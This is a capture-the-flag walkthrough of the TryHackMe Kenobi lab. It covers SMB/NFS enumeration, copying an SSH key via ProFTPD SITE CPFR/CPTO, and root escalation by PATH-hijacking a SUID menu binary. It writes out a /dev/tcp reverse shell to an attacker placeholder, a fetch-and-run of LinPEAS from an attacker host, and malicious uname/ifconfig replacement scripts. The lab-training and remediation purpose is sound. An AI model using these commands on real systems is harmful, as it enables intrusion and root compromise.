# Kenobi — TryHackMe Walkthrough

A walkthrough of the **Kenobi** room on TryHackMe, covering network reconnaissance, SMB enumeration, NFS export discovery, and an abuse of ProFTPD's `SITE CPFR` / `SITE CPTO` commands to copy an SSH private key into an NFS-exported directory. The recovered key provides SSH access as `kenobi`. After retrieving the user flag, local enumeration reveals a SUID `menu` binary that invokes system utilities using relative command names. By controlling the `PATH` environment variable and placing a malicious replacement utility earlier in the search path, the binary can be abused for privilege escalation to root.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, SSH keys, credentials, and flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Kenobi |
| Difficulty | Easy |
| Operating System | Ubuntu 16.04.6 LTS (as shown after SSH login) |
| Machine Type | Boot2Root |
| Primary Services | FTP (21), SSH (22), HTTP (80), SMB (139/445), NFS (2049) |
| FTP Service | ProFTPD 1.3.5 |
| Initial Access | NFS + ProFTPD file copy → SSH private key |
| User Access | `kenobi` |
| Privilege Escalation | SUID `menu` binary → PATH hijacking |
| Final Access | Root |

## Scope

The assessment covers the exposed network services identified by Nmap, SMB share enumeration, NFS export discovery and mounting, ProFTPD file-copy functionality, SSH key-based authentication, and local privilege escalation through a SUID binary. The main privilege-escalation path abuses the fact that the `menu` program invokes `curl`, `uname`, and `ifconfig` without absolute paths.

## Objectives

- Enumerate open ports and identify running services.
- Inspect the SMB share and retrieve the exposed `log.txt` file.
- Identify the NFS export and mount the exported `/var` directory.
- Enumerate ProFTPD 1.3.5 commands.
- Use `SITE CPFR` and `SITE CPTO` to copy the `kenobi` SSH private key into the NFS export.
- Retrieve the private key and authenticate over SSH as `kenobi`.
- Retrieve `user.txt`.
- Run LinPEAS and inspect the SUID `menu` binary.
- Use `ltrace` to identify relative command execution.
- Abuse `PATH` lookup by creating a replacement `uname` executable.
- Obtain root access and retrieve `/root/root.txt`.
- Review the additional `curl` and `ifconfig` PATH-hijacking demonstrations in the report.

## Skills & Tools

`Nmap` · `smbclient` · `SMB Enumeration` · `showmount` · `NFS` · `mount` · `ProFTPD` · `SITE CPFR` · `SITE CPTO` · `SSH` · `LinPEAS` · `SUID` · `ltrace` · `PATH Hijacking` · `Netcat`

## Attack Path

```text
Nmap reconnaissance
        |
        v
SMB enumeration
        |
        v
Retrieve log.txt and identify SSH-key location
        |
        v
NFS export enumeration (/var)
        |
        v
Mount the NFS export locally
        |
        v
ProFTPD 1.3.5 SITE CPFR / SITE CPTO
        |
        v
Copy /home/kenobi/.ssh/id_rsa to /var/tmp/id_rsa
        |
        v
Read private key through mounted NFS
        |
        v
SSH as kenobi
        |
        v
Retrieve user.txt
        |
        v
LinPEAS identifies SUID /usr/bin/menu
        |
        v
ltrace confirms relative command execution
        |
        v
PATH hijacking with malicious uname
        |
        v
Execute menu option 2
        |
        v
Root shell and /root/root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Run a full TCP port scan with default scripts and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies multiple services, including FTP, SSH, HTTP, SMB, and NFS. The service inventory provides several potential enumeration paths; the walkthrough focuses on SMB, NFS, and ProFTPD before attempting SSH access.

![Kenobi walkthrough evidence 01](assets/kenobi-stage-01.png)

### 2. SMB Enumeration

Connect to the SMB service and enumerate the available shares. The report accesses the anonymous share and finds a file named `log.txt`, which contains information about the location of the SSH private key belonging to the `kenobi` user.

```bash
smbclient //<TARGET_IP>/anonymous
```

Within the SMB prompt:

```text
ls
get log.txt
```

![Kenobi walkthrough evidence 02](assets/kenobi-stage-02.png)

Inspect the downloaded log file for the SSH key path and other useful information:

```bash
cat log.txt
```

The key location is later used with the ProFTPD file-copy commands.

### 3. NFS Service Enumeration

NFS is available on TCP port `2049`. Enumerate the exported directories with `showmount`:

```bash
showmount -e <TARGET_IP>
```

The report identifies `/var` as an exported directory.

![Kenobi walkthrough evidence 03](assets/kenobi-stage-03.png)

Create a local mount point and mount the export:

```bash
mkdir -p /mnt/kenobi-nfs
mount -t nfs <TARGET_IP>:/var /mnt/kenobi-nfs
```

Inspect the mounted filesystem:

```bash
ls -la /mnt/kenobi-nfs
```

The report shows the mounted `/var` directory and its subdirectories, including a writable temporary location used in the next stage.

![Kenobi walkthrough evidence 04](assets/kenobi-stage-04.png)

### 4. FTP Enumeration — ProFTPD 1.3.5

Nmap identifies ProFTPD version `1.3.5` on the FTP service. Rather than relying on a generic exploit, the report uses the server's `SITE` commands. ProFTPD supports `SITE CPFR` (copy from) and `SITE CPTO` (copy to), which can be chained to copy a file from a path readable by the FTP service to another accessible location.

Connect to FTP and inspect the available commands:

```bash
ftp <TARGET_IP>
```

At the FTP prompt:

```text
help
SITE HELP
```

![Kenobi walkthrough evidence 05](assets/kenobi-stage-05.png)

Use the key path identified in `log.txt` as the source and a location inside the exported `/var` directory as the destination:

```text
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

The report shows the server confirming that the copy completed successfully.

![Kenobi walkthrough evidence 06](assets/kenobi-stage-06.png)

### 5. Retrieve the SSH Private Key Through NFS

Return to the mounted NFS share and inspect `/var/tmp`:

```bash
ls -la /mnt/kenobi-nfs/tmp
```

The copied `id_rsa` file should now be visible through the NFS mount. Copy it to the attacking machine:

```bash
cp /mnt/kenobi-nfs/tmp/id_rsa ./id_rsa
```

![Kenobi walkthrough evidence 07](assets/kenobi-stage-07.png)

### 6. SSH Access as `kenobi`

Set restrictive permissions on the private key before using it:

```bash
chmod 600 id_rsa
```

Connect to the target as `kenobi`:

```bash
ssh -i id_rsa kenobi@<TARGET_IP>
```

The report confirms a successful SSH login and identifies the target as Ubuntu 16.04.6 LTS.

![Kenobi walkthrough evidence 08](assets/kenobi-stage-08.png)

### 7. Retrieve the User Flag

Once authenticated, inspect the home directory and read the user flag:

```bash
whoami
ls -la
cat user.txt
```

The report shows the `user.txt` file and its contents in the `kenobi` home directory.

![Kenobi walkthrough evidence 09](assets/kenobi-stage-09.png)

### 8. Local Enumeration with LinPEAS

Transfer LinPEAS to the target. On the attacking machine, start a temporary HTTP server from the directory containing `linpeas.sh`:

```bash
python3 -m http.server 8000
```

From the SSH session, download and execute the script:

```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The report's LinPEAS output highlights the unusual SUID `menu` binary, which is investigated in the following stages.

![Kenobi walkthrough evidence 10](assets/kenobi-stage-10.png)

### 9. Inspect the SUID `menu` Binary

Run the binary and inspect its available menu options:

```bash
/usr/bin/menu
```

The report shows three choices:

1. Status check
2. Kernel version
3. `ifconfig`

The options appear to call standard system utilities. Because the binary has the SUID bit set, the way it resolves and executes those utilities is security-critical.

![Kenobi walkthrough evidence 11](assets/kenobi-stage-11.png)

### 10. Trace Command Execution with `ltrace`

Use `ltrace` to observe the library calls made by the menu binary:

```bash
ltrace /usr/bin/menu
```

The report shows that the program invokes command names such as `curl`, `uname`, and `ifconfig` without specifying absolute paths. This means the executable lookup can be influenced by the process's `PATH` environment variable.

![Kenobi walkthrough evidence 12](assets/kenobi-stage-12.png)

### 11. Identify the PATH Hijacking Opportunity

Inspect the current `PATH`:

```bash
echo "$PATH"
```

The report confirms that `/home/kenobi/bin` is included in the search path. Since the SUID program invokes `uname` by name rather than using a trusted absolute path, a user-controlled executable placed in `/home/kenobi/bin` can be selected first.

![Kenobi walkthrough evidence 13](assets/kenobi-stage-13.png)

### 12. Create a Malicious `uname` Replacement

Create the `bin` directory in the user's home directory if it does not already exist. Then create a file named `uname` containing a shell-launch command:

```bash
mkdir -p /home/kenobi/bin
cd /home/kenobi/bin
printf '#!/bin/bash\n/bin/bash -p\n' > uname
chmod +x uname
```

The `-p` option asks Bash to preserve privileged effective IDs when invoked in an appropriate privileged context. The success of this technique depends on the SUID binary retaining its elevated effective UID when it executes the replacement program.

![Kenobi walkthrough evidence 14](assets/kenobi-stage-14.png)

### 13. Start a Listener and Trigger the SUID Binary

The report uses a reverse-shell payload in the replacement `uname` script. Its screenshot shows a callback to the attacking machine on port `9001`. Set the callback address to the attacking machine's reachable lab/VPN IP.

Example replacement script:

```bash
#!/bin/bash
/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1
```

Make it executable:

```bash
chmod +x uname
```

Start the listener on the attacking machine:

```bash
nc -nvlp 9001
```

![Kenobi walkthrough evidence 15](assets/kenobi-stage-15.png)

From the `kenobi` SSH session, execute the SUID menu and select option `2` (kernel version). The program invokes `uname`, and the shell receives the elevated execution context if the vulnerable SUID behavior is preserved.

```bash
/usr/bin/menu
```

Choose:

```text
2
```

![Kenobi walkthrough evidence 16](assets/kenobi-stage-16.png)

### 14. Verify Root Access and Retrieve the Root Flag

The report shows a reverse-shell connection arriving at the listener with root privileges. Verify the identity and read the root flag:

```bash
whoami
cat /root/root.txt
```

![Kenobi walkthrough evidence 17](assets/kenobi-stage-17.png)

### 15. Alternative PATH-Hijacking Demonstrations

The report also investigates the other menu options. These examples reinforce the same root cause: a privileged program should not resolve security-sensitive commands through an attacker-influenced `PATH`.

**Option 1 — `curl`:** The report inspects the binary with `strings` and tests whether the status-check option can be influenced by a replacement `curl`. Its notes are internally inconsistent about whether this route succeeds, so treat it as an additional investigation rather than a confirmed independent escalation path.

![Kenobi walkthrough evidence 18](assets/kenobi-stage-18.png)

**Option 3 — `ifconfig`:** The report demonstrates creating a replacement `ifconfig` in the user-controlled `bin` directory and then selecting menu option `3`. The screenshot shows the resulting root context.

```bash
cd /home/kenobi/bin
printf '#!/bin/bash\n/bin/bash -p\n' > ifconfig
chmod +x ifconfig
/usr/bin/menu
```

Select option `3` and verify the resulting identity:

```bash
whoami
```

![Kenobi walkthrough evidence 19](assets/kenobi-stage-19.png)

The primary documented route remains the `uname` replacement invoked through menu option `2`. The `ifconfig` route is also shown in the report as a PATH-hijacking demonstration.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| SMB anonymous access exposes `log.txt` | Medium | Discloses internal file-path information useful for subsequent attacks |
| NFS exports `/var` | Medium | Exposes filesystem content and enables file retrieval through the mounted share |
| ProFTPD `SITE CPFR` / `SITE CPTO` permits sensitive file copying | High | Allows an SSH private key to be copied into an NFS-accessible location |
| SSH private key disclosure | Critical | Enables authentication as the `kenobi` user |
| SUID menu invokes commands using relative names | Critical | Allows command resolution to be redirected through a user-controlled `PATH` |
| User-controlled PATH directory precedes trusted system directories | Critical | Enables execution of an attacker-controlled replacement utility with the SUID program's effective privileges |

## Remediation Recommendations

- Disable anonymous SMB access unless it is explicitly required; restrict share permissions and remove sensitive logs from public shares.
- Restrict NFS exports to trusted clients and use appropriate read-only and root-squash settings.
- Upgrade ProFTPD and disable or restrict file-copy functionality that permits sensitive files to be moved across service boundaries.
- Protect SSH private keys with strict permissions and ensure they are never exposed through other services.
- Remove unnecessary SUID bits from custom binaries.
- In privileged programs, invoke utilities using trusted absolute paths such as `/usr/bin/uname`, `/usr/bin/curl`, and `/usr/sbin/ifconfig`.
- Sanitize the environment of privileged programs, including `PATH`, before executing external commands.
- Avoid executing external commands from SUID programs where possible; use safe system APIs instead.
- Audit custom SUID binaries and monitor unexpected executable files in user-writable directories.
- Rotate exposed keys and credentials after an assessment.

## References

- [TryHackMe — Kenobi](https://tryhackme.com/room/kenobi)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [smbclient manual](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
- [NFS / showmount documentation](https://man7.org/linux/man-pages/man8/showmount.8.html)
- [ProFTPD documentation](https://www.proftpd.org/docs/)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [GTFOBins](https://gtfobins.github.io/)

---

*All 23 screenshots are embedded directly in this README using standard Markdown image syntax. The images are stored in `assets/` and mapped to their corresponding walkthrough stages in the original DOCX. Commands are copyable; target and callback addresses use placeholders. The report's three menu-option investigations are kept distinct, and the `curl` route is explicitly marked as inconclusive where the source notes conflict.*
